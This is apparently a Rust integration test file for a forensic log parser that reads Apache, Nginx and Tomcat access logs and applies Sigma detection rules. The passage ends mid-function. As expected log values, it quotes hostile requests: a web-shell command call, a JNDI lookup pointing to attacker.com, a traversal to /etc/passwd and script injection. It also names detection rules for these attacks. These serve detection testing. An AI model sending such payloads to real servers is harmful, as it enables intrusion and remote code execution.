// Copyright (C) 2026 Shirofune Security Co., Ltd.
//
// Unless explicitly acquired and licensed from Licensor under another license, the contents of this
// file are subject to the Reciprocal Public License ("RPL") Version 1.5, or subsequent versions as
// allowed by the RPL, and You may not copy or use this file in either source code or executable
// form, except in compliance with the terms and conditions of the RPL.
//
// All software distributed under the RPL is provided strictly on an "AS IS" basis, WITHOUT WARRANTY
// OF ANY KIND, EITHER EXPRESS OR IMPLIED, AND LICENSOR HEREBY DISCLAIMS ALL SUCH WARRANTIES,
// INCLUDING WITHOUT LIMITATION, ANY WARRANTIES OF MERCHANTABILITY, FITNESS FOR A PARTICULAR
// PURPOSE, QUIET ENJOYMENT, OR NON-INFRINGEMENT. See the RPL for specific language governing rights
// and limitations under the RPL.

//! `parse-file web-access-logs` and its `auto-parse` and `super-timeline` integration, on the
//! files of `test_files/web_access_logs/`: plaso's test log (against plaso's expected values), the
//! DFIR Artifact Museum's Nginx log, logs that Apache httpd, Nginx and Tomcat wrote for these
//! tests, and the synthetic files of `make_synthetic.py`.

use serde_json::Value;
use std::collections::{BTreeSet, HashMap};
use std::path::{Path, PathBuf};
use std::process::Command;

const ROOT: &str = "test_files/web_access_logs";
const LAB_APACHE: &str = "lab/C/xampp/apache/logs/access.log";
const LAB_NGINX: &str = "lab/C/nginx-1.30.6/logs/access.log";
const LAB_TOMCAT: &str = "lab/C/xampp/tomcat/logs/localhost_access_log.2026-12-26.txt";

struct Run {
    code: i32,
    stdout: String,
    stderr: String,
}

impl Run {
    fn all(&self) -> String {
        format!("{}{}", self.stdout, self.stderr)
    }
}

fn run(args: &[&str]) -> Run {
    let out = Command::new(env!("CARGO_BIN_EXE_juntei"))
        .current_dir(env!("CARGO_MANIFEST_DIR"))
        .args(args)
        .output()
        .expect("juntei runs");
    Run {
        code: out.status.code().unwrap_or(-1),
        stdout: String::from_utf8_lossy(&out.stdout).to_string(),
        stderr: String::from_utf8_lossy(&out.stderr).to_string(),
    }
}

fn fixture(path: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join(ROOT).join(path)
}

fn parse(input: &[&str], output: &Path, extra: &[&str]) -> Run {
    let mut args = vec!["parse-file", "web-access-logs"];
    args.extend(input);
    args.extend(["-o", output.to_str().unwrap(), "-K", "-q"]);
    args.extend(extra);
    run(&args)
}

/// Requests and alerts of `-t jsonl`.
fn tables(input: &[&str], extra: &[&str]) -> (Run, Vec<Value>, Vec<Value>) {
    let dir = tempfile::tempdir().unwrap();
    let mut all = extra.to_vec();
    all.extend(["-t", "jsonl"]);
    let r = parse(input, dir.path(), &all);
    let read = |name: &str| -> Vec<Value> {
        std::fs::read_to_string(dir.path().join(name))
            .map(|s| {
                s.lines()
                    .map(|l| serde_json::from_str(l).unwrap())
                    .collect()
            })
            .unwrap_or_default()
    };
    let requests = read("WebAccessLogs-Requests.jsonl");
    let alerts = read("WebAccessLogs-SigmaAlerts.jsonl");
    (r, requests, alerts)
}

fn file(path: &str) -> String {
    fixture(path).to_str().unwrap().to_owned()
}

fn requests(path: &str) -> Vec<Value> {
    let (r, rows, _) = tables(&["-f", &file(path)], &[]);
    assert_eq!(r.code, 0, "{}", r.all());
    rows
}

fn line(rows: &[Value], n: u64) -> &Value {
    rows.iter()
        .find(|r| r["SourceLine"] == n)
        .unwrap_or_else(|| panic!("line {n}"))
}

fn text<'a>(row: &'a Value, field: &str) -> &'a str {
    row[field].as_str().unwrap_or_default()
}

fn csv_rows(path: &Path) -> (Vec<String>, Vec<HashMap<String, String>>) {
    let mut reader = csv::Reader::from_path(path).unwrap();
    let header: Vec<String> = reader.headers().unwrap().iter().map(String::from).collect();
    let rows = reader
        .records()
        .map(|r| {
            header
                .iter()
                .cloned()
                .zip(r.unwrap().iter().map(String::from))
                .collect()
        })
        .collect();
    (header, rows)
}

fn copy_tree(from: &Path, to: &Path) {
    for entry in std::fs::read_dir(from).unwrap().flatten() {
        let target = to.join(entry.file_name());
        if entry.path().is_dir() {
            std::fs::create_dir_all(&target).unwrap();
            copy_tree(&entry.path(), &target);
        } else {
            std::fs::copy(entry.path(), target).unwrap();
        }
    }
}

/// plaso's `tests/parsers/text_plugins/apache_access.py` (commit 5db41321): 14 events, a warning
/// for line 8, and the values of the events it checks.
#[test]
fn plasos_test_log_gives_plasos_expected_values() {
    let rows = requests("plaso/apache_access.log");
    assert_eq!(rows.len(), 15);
    // plaso's warning: line 8's user agent has no closing quote. Juntei keeps the request as a
    // common line and reports the rest in Problems.
    let warned = line(&rows, 8);
    assert_eq!(
        text(warned, "RequestLine"),
        "GET /scripts/grok-py-test/configlib.py HTTP/1.1"
    );
    assert_eq!(text(warned, "LogFormat"), "common");
    assert!(
        warned["Problems"][0]
            .as_str()
            .unwrap()
            .contains("no closing quote")
    );
    let events: Vec<&Value> = rows.iter().filter(|r| r["SourceLine"] != 8).collect();
    assert_eq!(events.len(), 14);
    assert!(events.iter().all(|r| r["Timestamp"].is_string()));

    // event_data 0
    let r = events[0];
    assert_eq!(
        text(r, "RequestLine"),
        "GET /wp-content/themes/darkmode/header.php?install2 HTTP/1.1"
    );
    assert_eq!(
        (text(r, "Status"), text(r, "BytesSent"), text(r, "ClientIP")),
        ("200", "494", "10.0.0.1")
    );
    assert_eq!(
        (text(r, "Timestamp"), text(r, "TimeZoneOffset")),
        ("2016-01-13T19:31:16Z", "+00:00")
    );
    // event_data 4: 2016-01-13T19:31:20+02:00
    let r = events[4];
    assert_eq!(
        text(r, "RequestLine"),
        "GET /wp-content/themes/darkmode/evil.php?cmd=uname+-a HTTP/1.1"
    );
    assert_eq!(text(r, "Referer"), "http://localhost/");
    assert_eq!(
        text(r, "UserAgent"),
        "Mozilla/5.0 (X11; Linux i686; rv:2.0b12pre) Gecko/20100101 Firefox/4"
    );
    assert_eq!(
        (text(r, "Status"), text(r, "BytesSent"), text(r, "ClientIP")),
        ("200", "694", "192.168.0.2")
    );
    assert_eq!(
        (text(r, "Timestamp"), text(r, "TimeZoneOffset")),
        ("2016-01-13T17:31:20Z", "+02:00")
    );
    // event_data 8: vhost_combined
    let r = events[8];
    assert_eq!(
        (text(r, "Site"), text(r, "ServerPort"), text(r, "ClientIP")),
        ("plaso.log2timeline.net", "443", "192.168.0.2")
    );
    assert_eq!(r["Referer"], Value::Null);
    assert_eq!(
        text(r, "UserAgent"),
        "Mozilla/5.0 (Windows NT 7.1) AppleWebKit/534.30 (KHTML, like Gecko) Chrome/12.0.742.112 Safari/534.30"
    );
    assert_eq!(
        (
            text(r, "Status"),
            text(r, "BytesSent"),
            text(r, "Timestamp")
        ),
        ("200", "1063", "2018-01-13T19:31:17Z")
    );
    assert_eq!(text(r, "LogFormat"), "vhost_combined");
    // event_data 13: a user name
    let r = events[13];
    assert_eq!(text(r, "User"), "pyllyukko@EXAMPLE.COM");
    assert_eq!(text(r, "RequestLine"), "GET / HTTP/1.1");
    assert_eq!(
        (text(r, "Status"), text(r, "BytesSent"), text(r, "ClientIP")),
        ("200", "8264", "192.168.0.64")
    );
    assert_eq!(
        (text(r, "Timestamp"), text(r, "TimeZoneOffset")),
        ("2019-11-16T07:46:42Z", "+02:00")
    );
    // Line 13's request target holds quotes that are not escaped.
    let r = line(&rows, 13);
    assert_eq!(
        text(r, "URIQuery"),
        r#"action=edit&template=<script>alert("text")</script>"#
    );
    assert!(r["Problems"][0].as_str().unwrap().contains("not escaped"));
}

#[test]
fn each_server_writes_its_own_escapes_and_all_decode_alike() {
    let ua = r#"Mozilla/5.0 "quoted" \ agent café"#;
    for (path, number, server, offset) in [
        (LAB_APACHE, 26, "Apache", "+09:00"),
        (LAB_NGINX, 26, "Nginx", "-05:00"),
        (LAB_TOMCAT, 26, "Tomcat", "-03:30"),
    ] {
        let rows = requests(path);
        assert_eq!(rows.len(), 30, "{path}");
        assert!(rows.iter().all(|r| r["Problems"].is_null()), "{path}");
        let r = line(&rows, number);
        assert_eq!(text(r, "UserAgent"), ua, "{path}");
        assert_eq!(text(r, "Server"), server);
        assert_eq!(text(r, "TimeZoneOffset"), offset);
        // The 14:06:54 UTC request of the lab run, in each server's own time zone.
        assert_eq!(text(r, "Timestamp"), "2026-12-26T14:06:54Z", "{path}");
        assert_eq!(text(r, "LogFormat"), "combined");
    }
    // Apache and Nginx log a request target with UTF-8 bytes; Tomcat refused it.
    for path in [LAB_APACHE, LAB_NGINX] {
        let rows = requests(path);
        assert_eq!(text(line(&rows, 24), "URIStem"), "/café.html");
        assert_eq!(text(line(&rows, 25), "URIQuery"), r#"q="a\b""#);
    }
    let tomcat = requests(LAB_TOMCAT);
    let refused = line(&tomcat, 24);
    assert_eq!(text(refused, "RequestLine"), "GET - HTTP/1.1");
    assert_eq!(
        (text(refused, "Method"), refused["URIStem"].clone()),
        ("GET", Value::Null)
    );
    // A TLS handshake sent to the HTTP port.
    assert_eq!(line(&tomcat, 30)["RequestLine"], Value::Null);
    let apache = requests(LAB_APACHE);
    assert_eq!(text(line(&apache, 30), "RequestLine"), r"\x16\x03\x01\x02");
    assert_eq!(line(&apache, 30)["Method"], Value::Null);
    // HEAD without a body: Apache and Tomcat write -, Nginx 0.
    assert_eq!(line(&apache, 3)["BytesSent"], Value::Null);
    assert_eq!(text(line(&requests(LAB_NGINX), 3), "BytesSent"), "0");
    // The IPv6 tunnel request without a referer or user agent.
    let r = line(&apache, 23);
    assert_eq!(text(r, "ClientIP"), "2001:db8::7");
    assert_eq!(
        (r["Referer"].clone(), r["UserAgent"].clone()),
        (Value::Null, Value::Null)
    );
}

#[test]
fn every_lab_format_is_read() {
    for (path, format, extras) in [
        ("lab/C/Apache24/logs/access.log", "common", None),
        ("lab/C/Apache24/logs/extra_access.log", "common", Some(2)),
        ("lab/C/Apache24/logs/io_access.log", "combined", Some(2)),
        (
            "lab/C/Program Files/Apache Software Foundation/Apache2.4/logs/access.log",
            "vhost_common",
            None,
        ),
        (
            "lab/C/Program Files/Apache Software Foundation/Apache2.4/logs/other_vhosts_access.log",
            "vhost_combined",
            None,
        ),
        (
            "lab/C/nginx-1.30.6/logs/main_access.log",
            "combined",
            Some(1),
        ),
        (
            "lab/C/Program Files/Apache Software Foundation/Tomcat 10.1/logs/localhost_access_log.2026-12-26.txt",
            "common",
            None,
        ),
    ] {
        let rows = requests(path);
        assert_eq!(rows.len(), 30, "{path}");
        for r in &rows {
            assert_eq!(text(r, "LogFormat"), format, "{path}");
            assert_eq!(
                r["ExtraFields"].as_array().map(Vec::len),
                extras,
                "{path} {r}"
            );
            assert!(r["Problems"].is_null(), "{path} {r}");
        }
        if format.starts_with("vhost") {
            assert_eq!(text(&rows[0], "Site"), "host01");
        }
    }
    let rows = requests(
        "lab/C/Program Files/Apache Software Foundation/Apache2.4/logs/other_vhosts_access.log",
    );
    assert_eq!(text(&rows[0], "ServerPort"), "80");
    assert_eq!(text(&rows[0], "TimeZoneOffset"), "+05:30");
}

#[test]
fn the_museum_nginx_log_is_read_and_its_neighbour_is_not() {
    let rows = requests("museum/Linux/GeminiIntrusion/apache/Nginx Access Logs");
    assert_eq!(rows.len(), 5);
    assert!(rows.iter().all(|r| text(r, "Server") == "Nginx"));
    assert_eq!(text(&rows[1], "UserAgent"), "${jndi:ldap://attacker.com/a}");
    let dir = tempfile::tempdir().unwrap();
    let r = parse(
        &[
            "-f",
            &file("museum/Linux/GeminiIntrusion/var/log/apache2/modsec_audit.log"),
        ],
        dir.path(),
        &[],
    );
    assert_eq!(r.code, 1, "{}", r.all());
    assert!(
        r.all()
            .contains("No Apache, Nginx or Tomcat access log lines were found")
    );
}

#[test]
fn synthetic_variants_and_damage_are_read_or_reported() {
    let rows = requests("synthetic/C/Apache24/logs/access.log");
    assert_eq!(rows.len(), 18);
    assert!(rows.iter().all(|r| r["Problems"].is_null()));
    assert_eq!(text(line(&rows, 2), "User"), "Jane Analyst");
    assert_eq!(
        text(line(&rows, 3), "Timestamp"),
        "2026-12-25T15:00:02.123456Z"
    );
    assert_eq!(text(line(&rows, 5), "Timestamp"), "2027-01-01T00:30:00Z");
    assert_eq!(text(line(&rows, 6), "TimeZoneOffset"), "+13:45");
    assert_eq!(line(&rows, 7)["HTTPVersion"], Value::Null);
    assert_eq!(line(&rows, 8)["RequestLine"], Value::Null);
    assert_eq!(
        text(line(&rows, 12), "UserAgent"),
        r"tab\x09here\x0anewline\x01"
    );
    assert_eq!(text(line(&rows, 13), "UserAgent"), r"agent \xff\xfe");
    assert_eq!(text(line(&rows, 14), "UserAgent"), r"agent \q end");
    assert_eq!(
        line(&rows, 15)["ExtraFields"],
        serde_json::json!(["2716", "-", "rid-01"])
    );
    assert_eq!(line(&rows, 17)["URIQuery"], Value::Null);
    // A byte order mark and CR LF are not part of the values.
    assert_eq!(text(line(&rows, 1), "ClientIP"), "203.0.113.10");
    assert!(!text(line(&rows, 1), "Raw").contains(['\r', '\u{feff}']));

    let tomcat = requests("synthetic/C/tomcat/logs/localhost_access_log.2026-12-25.txt");
    assert_eq!(text(line(&tomcat, 2), "User"), "€uro😀");
    assert_eq!(text(line(&tomcat, 3), "UserAgent"), r"form\x0cfeed del\x7f");
    assert_eq!(text(line(&tomcat, 6), "UserAgent"), r"lone \ud800 end");
    let nginx = requests("synthetic/C/nginx/logs/access.log");
    assert_eq!(text(line(&nginx, 3), "User"), r#"ad"min"#);

    let rows = requests("synthetic/C/Apache24/logs/malformed_access.log");
    // Line 21 is empty.
    assert_eq!(rows.len(), 24);
    let unparsed: BTreeSet<u64> = rows
        .iter()
        .filter(|r| r["Timestamp"].is_null())
        .map(|r| r["SourceLine"].as_u64().unwrap())
        .collect();
    assert_eq!(unparsed, (10..=20).collect());
    for n in &unparsed {
        let r = line(&rows, *n);
        assert!(
            r["Problems"][0]
                .as_str()
                .unwrap()
                .starts_with("Not an access log line: "),
            "{r}"
        );
        assert!(!text(r, "Raw").is_empty());
        assert!(r["ClientIP"].is_null() && r["Method"].is_null());
    }
    assert!(
        line(&rows, 10)["Problems"][0]
            .as_str()
            .unwrap()
            .contains("Invalid time [26/Foo/2026:14:00:10 +0000]")
    );
    for (n, problem) in [
        (22, "not UTF-8"),
        (23, "not escaped"),
        (24, "no closing quote"),
        (25, "followed by more text"),
    ] {
        let r = line(&rows, n);
        assert!(r["Timestamp"].is_string());
        assert!(
            r["Problems"][0].as_str().unwrap().contains(problem),
            "{n}: {r}"
        );
    }
    assert_eq!(text(line(&rows, 22), "URIStem"), r"/caf\xe9");
}

#[test]
fn rotated_and_compressed_copies_are_read_and_damage_is_an_error() {
    let rows = requests("synthetic/C/Apache24/logs/access.log.2.gz");
    assert_eq!(rows.len(), 2);
    assert_eq!(text(&rows[1], "URIQuery"), "file=../../../etc/passwd");
    // Two gzip members, as `cat` joins them.
    assert_eq!(
        requests("synthetic/C/Apache24/logs/access.log.3.gz").len(),
        3
    );

    let (r, rows, _) = tables(&["-f", &file("synthetic/other/corrupt_access.log.gz")], &[]);
    assert_eq!(r.code, 1, "{}", r.all());
    assert!(r.all().contains("Could not finish reading"), "{}", r.all());
    // The lines read before the damage are kept, and none is cut short.
    assert!(rows.len() > 100, "{}", rows.len());
    for (i, row) in rows.iter().enumerate() {
        assert_eq!(text(row, "URIStem"), format!("/item/{i:04}"));
        assert!(row["Problems"].is_null());
    }
}

#[test]
fn directory_input_finds_access_logs_by_content() {
    let (r, rows, _) = tables(&["-d", &file("synthetic/C")], &[]);
    assert_eq!(r.code, 0, "{}", r.all());
    let files: BTreeSet<&str> = rows.iter().map(|r| text(r, "SourceFile")).collect();
    assert_eq!(
        files.into_iter().collect::<Vec<_>>(),
        [
            "Apache24/logs/access.log",
            "Apache24/logs/access.log.1",
            "Apache24/logs/access.log.2.gz",
            "Apache24/logs/access.log.3.gz",
            "Apache24/logs/malformed_access.log",
            "Apache24/logs/vhost_access.log",
            "Apache24/logs/voted_access.log",
            "nginx/logs/access.log",
            "sites/shop/web.log",
            "tomcat/logs/localhost_access_log.2026-12-25.txt",
        ]
    );
    assert!(
        r.stdout
            .contains("Access logs: 10 (Apache: 7, Nginx: 1, Tomcat: 1, server not known: 1)"),
        "{}",
        r.stdout
    );
    assert!(r.stdout.contains("Lines that are not access log lines: 11"));
    // The renamed log in a folder that names no server.
    let shop: Vec<_> = rows
        .iter()
        .filter(|r| text(r, "SourceFile") == "sites/shop/web.log")
        .collect();
    assert_eq!(shop.len(), 2);
    assert!(shop.iter().all(|r| r["Server"].is_null()));
    // Host names on both sides: the file's other lines decide.
    let voted: Vec<_> = rows
        .iter()
        .filter(|r| text(r, "SourceFile") == "Apache24/logs/voted_access.log")
        .collect();
    assert_eq!(
        (
            text(voted[2], "Site"),
            text(voted[2], "ClientIP"),
            text(voted[2], "User")
        ),
        ("www.example.com", "host03.example.org", "analyst")
    );

    // Not access logs: an empty or unrelated file given with -f, and a name -d does not read.
    for path in [
        "synthetic/C/Apache24/logs/error.log",
        "synthetic/C/Users/analyst/empty.log",
        "synthetic/C/Windows/Logs/CBS/CBS.log",
        "synthetic/C/inetpub/logs/LogFiles/W3SVC1/u_ex261226.log",
        "synthetic/C/Users/analyst/notes/access_notes.txt",
    ] {
        let dir = tempfile::tempdir().unwrap();
        let r = parse(&["-f", &file(path)], dir.path(), &[]);
        assert_eq!(r.code, 1, "{path}: {}", r.all());
        assert!(
            r.all()
                .contains("No Apache, Nginx or Tomcat access log lines were found")
        );
        assert!(!dir.path().join("WebAccessLogs-Requests.csv").exists());
    }
    assert_eq!(requests("synthetic/other/requests.txt").len(), 2);
    let dir = tempfile::tempdir().unwrap();
    let r = parse(&["-d", &file("synthetic/C/Users")], dir.path(), &[]);
    assert_eq!(r.code, 1, "{}", r.all());
    assert!(
        r.all()
            .contains("No Apache, Nginx or Tomcat access logs were found")
    );
}

#[test]
fn a_line_longer_than_the_limit_is_reported_and_the_next_lines_are_read() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("access.log");
    let good = "192.0.2.1 - - [26/Dec/2026:10:00:00 +0000] \"GET / HTTP/1.1\" 200 45\n";
    let long = format!(
        "192.0.2.1 - - [26/Dec/2026:10:00:01 +0000] \"GET /?q={} HTTP/1.1\" 200 45\n",
        "A".repeat(1024 * 1024)
    );
    std::fs::write(&log, format!("{good}{long}{good}")).unwrap();
    let (r, rows, _) = tables(&["-f", log.to_str().unwrap()], &[]);
    assert_eq!(r.code, 0, "{}", r.all());
    assert_eq!(rows.len(), 3);
    assert!(line(&rows, 2)["Timestamp"].is_null());
    assert!(
        line(&rows, 2)["Problems"][0]
            .as_str()
            .unwrap()
            .contains("longer than 1 MiB")
    );
    assert_eq!(text(line(&rows, 2), "Raw"), "");
    assert!(line(&rows, 3)["Timestamp"].is_string());
}

#[test]
fn directory_discovery_handles_rotations_and_long_first_requests() {
    use std::io::Write;
    let dir = tempfile::tempdir().unwrap();
    let logs = dir.path().join("nginx/logs");
    std::fs::create_dir_all(&logs).unwrap();
    let record = |size| {
        format!(
            "192.0.2.1 - - [26/Dec/2026:10:00:00 +0000] \"GET /index.html HTTP/1.1\" 200 45 \"-\" \"{}\"\n",
            "a".repeat(size)
        )
    };
    let short = record(10);
    let plain = record(24 * 1024) + &short;
    std::fs::write(logs.join("access.log.1"), &plain).unwrap();
    for (name, text) in [
        ("access.log-20261225.gz", short.clone()),
        ("access.log.2.gz", record(90 * 1024) + &short),
    ] {
        let mut gzip = flate2::write::GzEncoder::new(
            std::fs::File::create(logs.join(name)).unwrap(),
            flate2::Compression::fast(),
        );
        gzip.write_all(text.as_bytes()).unwrap();
        gzip.finish().unwrap();
    }
    std::fs::write(logs.join("error.log"), "x".repeat(80 * 1024)).unwrap();
    let (r, rows, _) = tables(&["-d", dir.path().to_str().unwrap()], &[]);
    assert_eq!(r.code, 0, "{}", r.all());
    assert_eq!(rows.len(), 5);
    assert!(rows.iter().all(|x| x["URIStem"] == "/index.html"));
    assert_eq!(rows.iter().filter(|x| x["SourceLine"] == 2).count(), 2);
}

#[test]
fn relative_input_uses_the_server_folder_without_exposing_it() {
    let dir = tempfile::tempdir().unwrap();
    let logs = dir.path().join("nginx/logs");
    std::fs::create_dir_all(&logs).unwrap();
    std::fs::copy(fixture(LAB_NGINX), logs.join("access.log")).unwrap();
    let output = dir.path().join("out");
    let result = Command::new(env!("CARGO_BIN_EXE_juntei"))
        .current_dir(&logs)
        .args(["parse-file", "web-access-logs", "-f", "access.log", "-o"])
        .arg(&output)
        .args(["-q", "-K"])
        .output()
        .unwrap();
    assert!(result.status.success(), "{result:?}");
    let (_, rows) = csv_rows(&output.join("WebAccessLogs-Requests.csv"));
    assert!(!rows.is_empty());
    assert!(
        rows.iter()
            .all(|row| row["Server"] == "Nginx" && row["SourceFile"] == "access.log")
    );
}

#[test]
fn auto_parse_applies_server_specific_rules_only_to_the_target_log() {
    let dir = tempfile::tempdir().unwrap();
    let evidence = dir.path().join("evidence");
    let host = evidence.join("HOST1/C");
    let nginx = host.join("nginx/logs");
    let iis = host.join("inetpub/logs/LogFiles/W3SVC1");
    for folder in [&nginx, &iis, &host.join("Windows/System32")] {
        std::fs::create_dir_all(folder).unwrap();
    }
    std::fs::write(nginx.join("access.log"),
        "192.0.2.1 - - [26/Dec/2026:10:00:00 +0000] \"GET /probe HTTP/1.1\" 200 45 \"-\" \"AgentX\"\n").unwrap();
    std::fs::write(iis.join("u_ex261226.log"),
        "#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) cs(Referer) sc-status\n2026-12-26 10:00:00 192.0.2.1 GET /probe - AgentX - 200\n").unwrap();
    let rule = dir.path().join("check.yml");
    for (service, expected, other) in [
        ("nginx", "WebAccessLogs", "IIS"),
        ("iis", "IIS", "WebAccessLogs"),
    ] {
        std::fs::write(&rule, format!(
            "title: Custom agent\nlogsource: {{category: webserver, service: {service}}}\ndetection:\n  selection:\n    cs(User-Agent)|contains: AgentX\n    cs(Referer): null\n  condition: selection\nlevel: medium\n"
        )).unwrap();
        let output = dir.path().join(service);
        let r = run(&[
            "auto-parse",
            "-d",
            evidence.to_str().unwrap(),
            "-o",
            output.to_str().unwrap(),
            "--sigma-rules",
            rule.to_str().unwrap(),
            "-q",
            "-K",
        ]);
        assert_eq!(r.code, 0, "{}", r.all());
        let category = output.join("HOST1/NetworkActivity");
        for (name, hits) in [(expected, 1), (other, 0)] {
            let (_, alerts) = csv_rows(&category.join(format!("{name}-SigmaAlerts.csv")));
            assert_eq!(
                alerts
                    .iter()
                    .filter(|a| a["RuleTitle"] == "Custom agent")
                    .count(),
                hits,
                "{service}: {name}"
            );
        }
    }
}

#[test]
fn csv_json_and_jsonl_hold_the_same_values() {
    let dir = tempfile::tempdir().unwrap();
    let input = file("lab");
    let mut tables = HashMap::new();
    for kind in ["csv", "json", "jsonl"] {
        let out = dir.path().join(kind);
        let r = parse(&["-d", &input], &out, &["--sigma", "-t", kind]);
        assert_eq!(r.code, 0, "{}", r.all());
        tables.insert(kind, out);
    }
    for name in ["WebAccessLogs-Requests", "WebAccessLogs-SigmaAlerts"] {
        let jsonl: Vec<Value> =
            std::fs::read_to_string(tables["jsonl"].join(format!("{name}.jsonl")))
                .unwrap()
                .lines()
                .map(|l| serde_json::from_str(l).unwrap())
                .collect();
        let json: Vec<Value> = serde_json::from_str(
            &std::fs::read_to_string(tables["json"].join(format!("{name}.json"))).unwrap(),
        )
        .unwrap();
        assert_eq!(json, jsonl, "{name}");
        let (header, csv) = csv_rows(&tables["csv"].join(format!("{name}.csv")));
        assert_eq!(csv.len(), jsonl.len());
        for (c, j) in csv.iter().zip(&jsonl) {
            let keys: Vec<_> = j.as_object().unwrap().keys().cloned().collect();
            assert_eq!(header, keys);
            for (k, v) in j.as_object().unwrap() {
                let expected = match v {
                    Value::Null => String::new(),
                    Value::String(s) => s.clone(),
                    Value::Number(n) => n.to_string(),
                    Value::Array(items) if k == "Problems" => items
                        .iter()
                        .map(|i| i.as_str().unwrap())
                        .collect::<Vec<_>>()
                        .join("; "),
                    other => other.to_string(),
                };
                assert_eq!(c[k], expected, "{name} {k}");
            }
        }
    }
}

#[test]
fn the_sigma_scan_applies_the_rules_that_are_not_iis_only() {
    let (r, rows, alerts) = tables(&["-f", &file(LAB_NGINX)], &["--sigma"]);
    assert_eq!(r.code, 0, "{}", r.all());
    assert!(r.stdout.contains("Sigma rules: 21"), "{}", r.stdout);
    assert!(r.stdout.contains("Rule matches: 15"), "{}", r.stdout);
    let hits: BTreeSet<(u64, &str)> = alerts
        .iter()
        .map(|a| (a["SourceLine"].as_u64().unwrap(), text(a, "RuleTitle")))
        .collect();
    for expected in [
        (9, "SQL Injection Strings In URI"),
        (9, "Suspicious User-Agents Related To Recon Tools"),
        (10, "Source Code Enumeration Detection by Keyword"),
        (11, "Path Traversal Exploitation Attempts"),
        (13, "Cross Site Scripting Strings"),
        (14, "Server Side Template Injection Strings"),
        (15, "Java Payload Strings"),
        (19, "Windows Webshell Strings"),
        (22, "Suspicious Windows Strings In URI"),
        (23, "Webshell ReGeorg Detection Via Web Logs"),
    ] {
        assert!(hits.contains(&expected), "{expected:?}");
    }
    let a = alerts.iter().find(|a| a["SourceLine"] == 19).unwrap();
    for column in [
        "Timestamp",
        "TimeZoneOffset",
        "SourceFile",
        "Server",
        "ClientIP",
        "Method",
        "URIStem",
        "URIQuery",
        "Status",
    ] {
        assert_eq!(a[column], line(&rows, 19)[column], "{column}");
    }
    assert_eq!(text(a, "Level"), "high");
    assert!(!text(a, "RuleID").is_empty() && !text(a, "RuleSource").is_empty());
    // No IIS-only rule: the shared pack's own rules are all for the IIS service.
    assert!(alerts.iter().all(|a| {
        !text(a, "RuleSource").contains("Yamato-Security/iis-sigma-rules")
            && !text(a, "RuleTitle").contains("IIS Request")
    }));

    // ReGeorg's rule needs empty referer and user agent fields: a common log has none.
    let (_, _, alerts) = tables(
        &["-f", &file("lab/C/Apache24/logs/access.log")],
        &["--sigma"],
    );
    assert_eq!(alerts.len(), 12);
    assert!(
        alerts
            .iter()
            .all(|a| text(a, "RuleTitle") != "Webshell ReGeorg Detection Via Web Logs")
    );
}

#[test]
fn custom_rules_apply_only_to_their_server() {
    let dir = tempfile::tempdir().unwrap();
    let rules = dir.path().join("rules");
    std::fs::create_dir_all(&rules).unwrap();
    let rule = |id: &str, service: &str| {
        format!(
            "title: Tunnel Request {service}\nid: {id}\nstatus: test\nlogsource:\n    category: webserver\n    service: {service}\ndetection:\n    selection:\n        cs-uri-stem|endswith: '/tunnel.jsp'\n    condition: selection\nlevel: medium\n"
        )
    };
    std::fs::write(
        rules.join("nginx.yml"),
        rule("6f1a8b8e-6a4b-4c63-9a52-3d3b3f0e0001", "nginx"),
    )
    .unwrap();
    std::fs::write(
        rules.join("iis.yml"),
        rule("6f1a8b8e-6a4b-4c63-9a52-3d3b3f0e0002", "iis"),
    )
    .unwrap();
    let rules_arg = rules.to_str().unwrap();
    for (path, hits) in [(LAB_NGINX, 1), (LAB_APACHE, 0)] {
        let (r, _, alerts) = tables(&["-f", &file(path)], &["--sigma-rules", rules_arg]);
        assert_eq!(r.code, 0, "{}", r.all());
        assert!(r.stdout.contains("Sigma rules: 22"), "{}", r.stdout);
        let custom: Vec<_> = alerts
            .iter()
            .filter(|a| text(a, "RuleTitle").starts_with("Tunnel Request"))
            .collect();
        assert_eq!(custom.len(), hits, "{path}");
        assert!(
            custom
                .iter()
                .all(|a| text(a, "RuleTitle") == "Tunnel Request nginx")
        );
    }
    std::fs::remove_file(rules.join("nginx.yml")).unwrap();
    let out = dir.path().join("out");
    let r = parse(
        &["-f", &file(LAB_NGINX)],
        &out,
        &["--sigma-rules", rules_arg],
    );
    assert_eq!(r.code, 1, "{}", r.all());
    assert!(
        r.all()
            .contains("No applicable Apache, Nginx or Tomcat webserver rules")
    );
}

#[test]
fn outputs_are_protected_and_replaced_only_with_clobber() {
    let dir = tempfile::tempdir().unwrap();
    let out = dir.path().join("out");
    let input = file(LAB_NGINX);
    let r = parse(&["-f", &input], &out, &["--sigma"]);
    assert_eq!(r.code, 0, "{}", r.all());
    let r = parse(&["-f", &input], &out, &["--sigma"]);
    assert_eq!(r.code, 1, "{}", r.all());
    // Without --sigma, an earlier alert table would be stale.
    let r = parse(&["-f", &input], &out, &[]);
    assert_eq!(r.code, 1, "{}", r.all());
    let r = parse(&["-f", &input], &out, &["-C"]);
    assert_eq!(r.code, 0, "{}", r.all());
    assert!(out.join("WebAccessLogs-Requests.csv").exists());
    assert!(!out.join("WebAccessLogs-SigmaAlerts.csv").exists());

    // The input evidence is never an output table.
    let evidence = dir.path().join("evidence");
    std::fs::create_dir_all(&evidence).unwrap();
    let named = evidence.join("WebAccessLogs-Requests.csv");
    std::fs::copy(&input, &named).unwrap();
    let before = std::fs::read(&named).unwrap();
    let r = parse(&["-f", named.to_str().unwrap()], &evidence, &["-C"]);
    assert_eq!(r.code, 1, "{}", r.all());
    assert_eq!(std::fs::read(&named).unwrap(), before);
}

#[test]
fn help_names_the_command_and_its_options() {
    let r = run(&["parse-file", "web-access-logs", "-h"]);
    assert_eq!(r.code, 0, "{}", r.all());
    for needle in [
        "juntei parse-file web-access-logs <INPUT> -o <DIR> [OPTIONS]",
        "Apache httpd",
        "--directory <DIR>",
        "--file <FILE>",
        "--output <DIR>",
        "--output-type <TYPE>",
        "--clobber",
        "--sigma",
        "--sigma-rules <PATH>",
        "--rule-notices",
    ] {
        assert!(r.stdout.contains(needle), "{needle}: {}", r.stdout);
    }
    let r = run(&["parse-file", "-h"]);
    assert!(r.stdout.contains("web-access-logs"), "{}", r.stdout);
    // The commands may start at different times and take different amounts of time.
    let notices = |stdout: &str| {
        stdout
            .lines()
            .filter(|line| {
                !line.contains("Start time:")
                    && !line.contains("End time:")
                    && !line.contains("Elapsed time:")
            })
            .collect::<Vec<_>>()
